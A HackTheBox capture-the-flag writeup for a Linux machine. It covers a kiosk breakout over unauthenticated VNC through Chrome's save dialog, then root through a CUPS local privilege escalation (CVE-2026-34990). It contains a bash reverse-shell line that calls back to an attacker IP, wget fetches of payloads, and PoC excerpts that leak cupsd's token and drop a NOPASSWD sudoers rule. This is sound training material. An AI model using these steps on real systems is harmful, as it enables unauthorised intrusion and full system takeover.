---
title: HackTheBox - OpGiltDoctrine-DIY
description: Full walkthrough of the HackTheBox Easy machine OpGiltDoctrine-DIY - an unauthenticated VNC service drops straight into a fullscreen bank-queue kiosk, a hyperlink printed on the generated queue ticket opens Chrome, and Chrome's Ctrl+S save dialog becomes a full file browser that we use to launch a terminal as kiosk-user. Root is CVE-2026-34990, a CUPS <= 2.4.16 local privilege escalation that leaks the privileged "Local" authorization token and races a root-owned file write into /etc/sudoers.d.
date: 2026-12-22
slug: HackTheBox-OpGiltDoctrine-DIY
teaser: /assets/images/htb-opgiltdoctrine-diy/teaser.png
categories:
- hackthebox
tags:
- hackthebox
- linux
- easy
- vnc
- no-auth
- kiosk-breakout
- gtk-file-dialog
- cups
- CVE-2026-34990
- privilege-escalation
htb:
  machine: OpGiltDoctrine-DIY
  os: Linux
  difficulty: Easy
  icon: /assets/images/htb-opgiltdoctrine-diy/icon.png
---
OpGiltDoctrine-DIY is an Easy-rated Linux machine with no classic "web app -> shell" chain at all - the entire foothold is a GUI breakout. The box exposes a **VNC** service that requires no authentication, and connecting to it drops you straight into a fullscreen *Wrenford Bank* self-service queue-ticket kiosk with no desktop around it. Working the kiosk the way a customer would - enter a mobile number, pick a service, print a ticket - produces a queue ticket that includes a clickable **hyperlink**. Clicking it launches **Chrome**, and Chrome's **Ctrl+S** "Save page" dialog is a full GTK file browser over the `kiosk-user` home directory. From there we browse the filesystem and launch a terminal emulator, escaping the kiosk to an interactive shell as `kiosk-user`. Privilege escalation is **CVE-2026-34990**, a local privilege escalation in CUPS `<= 2.4.16`: a loopback trap leaks cupsd's privileged `Local` authorization token, which is then replayed to race a root-owned file write of a `NOPASSWD` rule into `/etc/sudoers.d/`.

# Nmap

```console
┌──(kali㉿kali)-[~/Desktop/HTB/OpGiltDoctrine-DIY]
└─$ nmap -sC -sV -oN nmap_out 10.129.245.0
Nmap scan report for 10.129.245.0
Host is up (0.18s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 54:92:17:47:c6:a5:4b:a0:cd:1e:61:16:4b:4e:fb:11 (ECDSA)
|_  256 cd:ee:75:1f:e1:26:b3:4a:c8:5f:ab:84:92:92:b9:d2 (ED25519)
5900/tcp open  vnc     VNC (protocol 3.8)
| vnc-info:
|   Protocol version: 3.8
|   Security types:
|     None (1)
|_  WARNING: Server does not require authentication
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Two ports: **SSH** (OpenSSH 8.9p1 pins the box to Ubuntu 22.04) and **VNC** on `5900`. The interesting line is right there in the script output - the VNC server advertises security type **`None (1)`**, and nmap flags it: *"Server does not require authentication."* There are no credentials to find; we can just connect.

# Foothold - unauthenticated VNC into a kiosk

Connecting with any VNC client goes through with no password prompt:

```console
┌──(kali㉿kali)-[~/Desktop/HTB/OpGiltDoctrine-DIY]
└─$ vncviewer 10.129.245.0:5900
TigerVNC viewer v1.15.0
...
 CConnection: Server supports RFB protocol version 3.8
 CConnection: Using RFB protocol version 3.8
 CConnection: Choosing security type None(1)
 CConn:       Using pixel format depth 24 (32bpp) little-endian rgb888
```

The session is a single fullscreen application - no window manager, no taskbar, no desktop - a *Wrenford Bank* kiosk sitting on a **"Swipe Up to Start"** splash:

![](/assets/images/htb-opgiltdoctrine-diy/01_vnc_welcome.png)

This is the classic kiosk-breakout setup: the whole point is that we're trapped inside one app and the escape is going to come from some feature of that app that quietly hands us a filesystem or a shell. First, though, we drive it like a normal user to see what it does.

Swiping up (click-drag upward) advances to a numeric keypad asking for a **mobile number**. Any value works - the kiosk doesn't validate it against anything:

![](/assets/images/htb-opgiltdoctrine-diy/02_mobile_keypad.png)

**Enter** moves on to a **Select a Service** grid (two pages of banking services - Cash Deposit, Cash Withdrawal, Open New Account, Foreign Exchange, etc.):

![](/assets/images/htb-opgiltdoctrine-diy/03_select_service.png)

Picking any service generates a **Queue Ticket** - a ticket number, the chosen service, and the mobile number we entered:

![](/assets/images/htb-opgiltdoctrine-diy/04_queue_ticket.png)

## The breakout - a hyperlink on the ticket

Scrolling the ticket preview to the bottom is where the kiosk hands us the escape. Underneath the "Thank you for choosing Wrenford Bank" footer there's a **clickable hyperlink** to `https://wrenfordbank.htb`:

![](/assets/images/htb-opgiltdoctrine-diy/05_ticket_link.png)

A live, clickable link inside a locked-down kiosk is exactly the kind of thing that breaks it open - following a link needs a browser, and a browser is a whole new application with file dialogs, save prompts, and address bars that the kiosk author didn't lock down. Clicking it launches **Chrome**. The target hostname doesn't resolve (the box has no DNS for `wrenfordbank.htb`), so we land on Chrome's offline error page - but that's irrelevant. What we wanted was the browser chrome itself:

![](/assets/images/htb-opgiltdoctrine-diy/06_chrome_breakout.png)

In Chrome, **`Ctrl+S`** ("Save page as...") opens a GTK **save dialog**, and that dialog is a full-blown file browser over the `kiosk-user` home directory. Browsing *up* to the home folder shows the whole account - `.cache`, `.config`, `.local`, `.vnc`, `Downloads`, and the kiosk app's own source tree:

![](/assets/images/htb-opgiltdoctrine-diy/07_save_dialog_home.png)

The `wrenford-kiosk` directory is the kiosk application itself - a Python project (`.venv`, `models`, `screens`, `services`, `templates`, `widgets`, `database`, ...) - confirming the whole "bank kiosk" is just a local GUI app running as `kiosk-user`:

![](/assets/images/htb-opgiltdoctrine-diy/08_save_dialog_kiosk_app.png)

From the file chooser we browse the filesystem and launch a terminal emulator, which drops us out of the kiosk and into an interactive shell as **`kiosk-user`** - the terminal window opens right on top of the kiosk's "Your Queue Ticket" screen:

![](/assets/images/htb-opgiltdoctrine-diy/09_terminal_breakout.png)

A quick `ls` in that terminal confirms we've fully escaped the kiosk - the home directory holds the `wrenford-kiosk` app source, the `wrenfordbank.htb.html` page Chrome just saved for us, and **`user.txt`**, which gives us the user flag (shown in the terminal above).

## Getting a comfortable shell

The kiosk-launched terminal works, but it's tied to the VNC session and awkward to type into. To make the rest of the work comfortable we pull a reverse shell. On the attack box, serve a tiny payload and listener:

```bash
# shell.sh
/bin/bash -i >& /dev/tcp/10.10.14.2/9001 0>&1
```

```console
┌──(kali㉿kali)-[~/Desktop/HTB/OpGiltDoctrine-DIY/www]
└─$ python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.129.245.0 - - [22/Dec/2026 00:23:39] "GET /shell.sh HTTP/1.1" 200 -
```

From the kiosk-user terminal, pull the reverse shell and fire it:

```console
kiosk-user@DIY:~$ wget http://10.10.14.2:8000/shell.sh
kiosk-user@DIY:~$ bash shell.sh
```

```console
┌──(kali㉿kali)-[~/Desktop/HTB/OpGiltDoctrine-DIY]
└─$ nc -lvnp 9001
listening on [any] 9001 ...
connect to [10.10.14.2] from (UNKNOWN) [10.129.245.0] ...
kiosk-user@DIY:~$
```

# Privilege escalation - CVE-2026-34990 (CUPS <= 2.4.16 LPE)

## Enumeration

`kiosk-user` has no `sudo` rights and no obvious SUID wins. Looking at listening sockets confirms what's running locally: the VNC we came in on is **`x11vnc`**, and - more interestingly - **CUPS** (`cupsd`) is listening on the loopback IPP port `631`:

```console
kiosk-user@DIY:~$ ss -tlnp
State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
LISTEN 0      128          0.0.0.0:22        0.0.0.0:*
LISTEN 0      4096       127.0.0.1:631       0.0.0.0:*
LISTEN 0      32           0.0.0.0:5900      0.0.0.0:*     users:(("x11vnc",pid=8974,fd=8))
LISTEN 0      4096   127.0.0.53%lo:53        0.0.0.0:*
LISTEN 0      128             [::]:22           [::]:*
LISTEN 0      4096           [::1]:631          [::]:*
LISTEN 0      32              [::]:5900         [::]:*     users:(("x11vnc",pid=8974,fd=9))
```

CUPS binds loopback only, so it never showed up in the external nmap - but locally it's right there. The `Server` header pins the version:

```console
kiosk-user@DIY:~$ curl -sI http://127.0.0.1:631 | grep -i '^Server:'
Server: CUPS/2.4 IPP/2.1
```

A CUPS `2.4.x` build in the `<= 2.4.16` range on a local-only daemon is the whole privilege-escalation path: **CVE-2026-34990** (original disclosure by Asim Viladi Oglu Manizada, [GHSA-c54j-2vqw-wpwp](https://github.com/OpenPrinting/cups/security/advisories/GHSA-c54j-2vqw-wpwp)).

## Root cause

CUPS supports a privileged **loopback "Local" authentication** mode: when `cupsd` makes an IPP request to a service on `127.0.0.1` that answers with a `WWW-Authenticate: Local` challenge, `libcups` reads the local authorization token (from `certs/0`) and replays it as `Authorization: Local <token>`. That token is effectively root-equivalent against `cupsd`'s own admin interface. The bug is that an *unprivileged* local user can trick `cupsd` into performing that handshake against a listener **they** control, and so capture the token. The attack is two stages:

1. **Leak the token.** Stand up a fake IPP endpoint on loopback, then call `CUPS-Create-Local-Printer` with the printer's `device-uri` pointed at it. `cupsd` connects out to "the printer", the trap answers with a `401 ... WWW-Authenticate: Local` challenge, and `cupsd` dutifully re-sends the request carrying its privileged `Local` token - which the trap records.

2. **Race a root-owned file write.** Holding the leaked token, create a second local printer whose `device-uri` is `file:///etc/sudoers.d/<file>`, mark it `raw` + shared + accepting, and submit a gzip-compressed print "job" whose decompressed payload is a sudoers line. `cupsd` writes the job to the `file://` device **as root**, dropping a `NOPASSWD: ALL` rule for our user. `sudo -s` then gives a root shell.

The two relevant request helpers in the PoC make the mechanism explicit - the trap that re-challenges `cupsd` to harvest the token:

```python
# Probe that mirrors CUPS' privileged-loopback auth option; this is what
# makes libcups pull certs/0 and replay it as "Authorization: Local ...".
CHALLENGE = (
    b"HTTP/1.1 401 Unauthorized\r\n"
    b"WWW-Authenticate: Local trc=\"y\"\r\n"
    b"Content-Length: 0\r\n"
    b"Connection: close\r\n"
    b"\r\n"
)
```

and the payload written to the `file://` target, which for the default (non-`--check`) mode is a sudoers drop-in:

```python
self.sudoers = Path(f"/etc/sudoers.d/cve-2026-34990-{self.user}-{secrets.token_hex(6)}")
self.target  = self.sudoers
self.payload = f"{self.user} ALL=(ALL) NOPASSWD: ALL\n".encode("ascii")
```

## Exploitation

With the version confirmed, pull the PoC down from the same `http.server` that's still running on the attack box:

```console
kiosk-user@DIY:~$ wget http://10.10.14.2:8000/CVE-2026-34990.py
```

```console
10.129.245.0 - - [22/Dec/2026 00:29:18] "GET /CVE-2026-34990.py HTTP/1.1" 200 -
```

The PoC automates both stages - run it as `kiosk-user` with no arguments and it harvests the token, races the file write, and (on success) hands back a root shell:

```console
kiosk-user@DIY:~$ python3 CVE-2026-34990.py

 ██████╗ ██╗  ██╗ ██████╗██╗   ██╗██████╗ ███████╗██████╗ ███████╗ ██████╗ ██╗     ██████╗ ██╗███████╗██████╗
██╔═████╗╚██╗██╔╝██╔════╝╚██╗ ██╔╝██╔══██╗██╔════╝██╔══██╗██╔════╝██╔═══██╗██║     ██╔══██╗██║██╔════╝██╔══██╗
██║██╔██║ ╚███╔╝ ██║      ╚████╔╝ ██████╔╝███████╗██████╔╝█████╗  ██║   ██║██║     ██║  ██║██║█████╗  ██████╔╝
████╔╝██║ ██╔██╗ ██║       ╚██╔╝  ██╔══██╗╚════██║██╔══██╗██╔══╝  ██║   ██║██║     ██║  ██║██║██╔══╝  ██╔══██╗
╚██████╔╝██╔╝ ██╗╚██████╗   ██║   ██████╔╝███████║██║  ██║███████╗╚██████╔╝███████╗██████╔╝██║███████╗██║  ██║
 ╚═════╝ ╚═╝  ╚═╝ ╚═════╝   ╚═╝   ╚═════╝ ╚══════╝╚═╝  ╚═╝╚══════╝ ╚═════╝ ╚══════╝╚═════╝ ╚═╝╚══════╝╚═╝  ╚═╝
  CVE-2026-34990 :: CUPS <= 2.4.16 Local Privilege Escalation
  automation by 0xcybersoldier

[*] Triggering CUPS token leak as kiosk-user...
[+] Captured CUPS Local authorization token
[*] File-write race: attempt 1/8, queue cve34990f04685226
[-] No root file yet (last HTTP/IPP result: Reply(http=200, status=0))
[*] File-write race: attempt 2/8, queue cve34990f43350385
[-] No root file yet (last HTTP/IPP result: Reply(http=200, status=0))
[*] File-write race: attempt 3/8, queue cve34990f19945975
[-] No root file yet (last HTTP/IPP result: Reply(http=200, status=0))
[*] File-write race: attempt 4/8, queue cve34990f52564513
[+] Root access confirmed; starting requested action
root@DIY:/home/kiosk-user#
```

The token leaks on the first try (`[+] Captured CUPS Local authorization token`); the file-write race is probabilistic and wins here on attempt **4 of 8**. Once the `NOPASSWD` sudoers rule lands, the PoC runs `sudo -s` for us and we're `root`:

```console
root@DIY:/home/kiosk-user# id
uid=0(root) gid=0(root) groups=0(root)
root@DIY:/home/kiosk-user# cat /root/root.txt
****************************
```

Rooted.

# Recap

- **5900/VNC** advertises security type `None` - unauthenticated access straight into a fullscreen *Wrenford Bank* kiosk.
- The kiosk prints a **hyperlink** on its queue ticket; clicking it opens **Chrome**, and Chrome's **Ctrl+S** save dialog is a full file browser we use to launch a terminal as **`kiosk-user`** → `user.txt`.
- **CVE-2026-34990** (CUPS `<= 2.4.16`) leaks cupsd's privileged `Local` token via a loopback trap and races a root-owned write of a `NOPASSWD` rule into `/etc/sudoers.d/` → **root**.
